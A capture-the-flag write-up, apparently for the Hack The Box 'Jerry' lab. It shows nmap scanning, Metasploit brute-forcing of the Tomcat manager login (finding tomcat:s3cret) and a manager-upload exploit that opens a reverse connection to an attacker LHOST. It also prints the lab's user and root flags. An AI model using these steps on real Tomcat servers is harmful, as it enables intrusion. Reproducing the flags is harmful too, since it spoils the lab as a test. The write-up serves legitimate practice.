# Jerry Machine 
![alt text](assets/image-2.png)
## Tools
- Nmap
- Metasploit

## Attack Method
- Brute forcing
- Upload

## Flags 
- User Flag: 7004dbcef0f854e0fb401875f26ebd00
- Root Flag: 04a8b36e1545a455393d067e772fe90e


# Practice 
## Scanning 
<pre>
$ nmap -sV -sC -sS 10.10.10.95 -v 
</pre>
![alt text](assets/image.png)
## Attack
### Brute forcing 
<pre>
$ msfconsole
$ use auxiliary/scanner/http/tomcat_mgr_login
$ set RHOST 10.10.10.95
$ run
</pre>
=> login successful: tomcat:s3cret
### Upload file Attack
<pre>
$ use exploit/multi/http/tomcat_mgr_upload
$ set LHOST 10.10.14.27
$ set RHOST 10.10.10.95
$ set RPORT 8080
$ set HttpUsername tomcat
$ set HttpPassword s3cret
$ run
</pre>
# Find Flags
![alt text](assets/image-1.png)